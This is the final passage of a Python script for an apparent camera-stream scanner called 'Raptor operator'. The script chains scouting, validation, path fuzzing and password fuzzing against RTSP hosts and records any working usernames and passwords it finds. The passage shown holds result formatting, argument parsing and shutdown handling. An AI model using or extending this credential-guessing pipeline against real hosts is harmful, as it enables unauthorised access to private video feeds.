        url = f"rtsp://{ip}:{port}/"

    creds = None
    if source == "passfuzz" and result.get("working_creds"):
        c     = result["working_creds"][0]
        creds = {"user": c["user"], "password": c["password"]}

    if source == "passfuzz" and result.get("working_creds"):
        media_type = result["working_creds"][0].get("media_type", "")
    else:
        media_type = result.get("media_type", "")

    return {
        "ip":         ip,
        "port":       port,
        "source":     source,
        "stream_url": url,
        "creds":      creds,
        "media_type": media_type,
        "server":     result.get("server"),
        "realm":      result.get("realm"),
        "ts":         datetime.now(timezone.utc).isoformat(),
    }


# ── entry point ───────────────────────────────────────────────────────────────
def _parse_args():
    ap = argparse.ArgumentParser(
        description="Raptor operator — scout → validate → pathfuzz → passfuzz"
    )
    ap.add_argument("--scout-conc",  type=int, default=cfg.SCOUT_CONCURRENCY)
    ap.add_argument("--val-conc",    type=int, default=cfg.VALIDATE_WORKERS)
    ap.add_argument("--path-conc",   type=int, default=cfg.PATHFUZZ_WORKERS)
    ap.add_argument("--pass-conc",   type=int, default=cfg.PASSFUZZ_WORKERS)
    ap.add_argument("--no-pathfuzz", action="store_true")
    ap.add_argument("--no-passfuzz", action="store_true")
    return ap.parse_args()


async def _main():
    args     = _parse_args()
    operator = Operator(args)
    loop     = asyncio.get_running_loop()

    def _shutdown():
        log("OPERATOR", "WARN", "Ctrl+C received — stopping gracefully...")
        operator.stop.set()
        for task in asyncio.all_tasks(loop):
            task.cancel()

    try:
        import signal
        loop.add_signal_handler(signal.SIGINT,  _shutdown)
        loop.add_signal_handler(signal.SIGTERM, _shutdown)
    except NotImplementedError:
        pass  # Windows: KeyboardInterrupt handled below

    try:
        await operator.run()
    except (KeyboardInterrupt, asyncio.CancelledError):
        pass


if __name__ == "__main__":
    try:
        asyncio.run(_main())
    except KeyboardInterrupt:
        pass
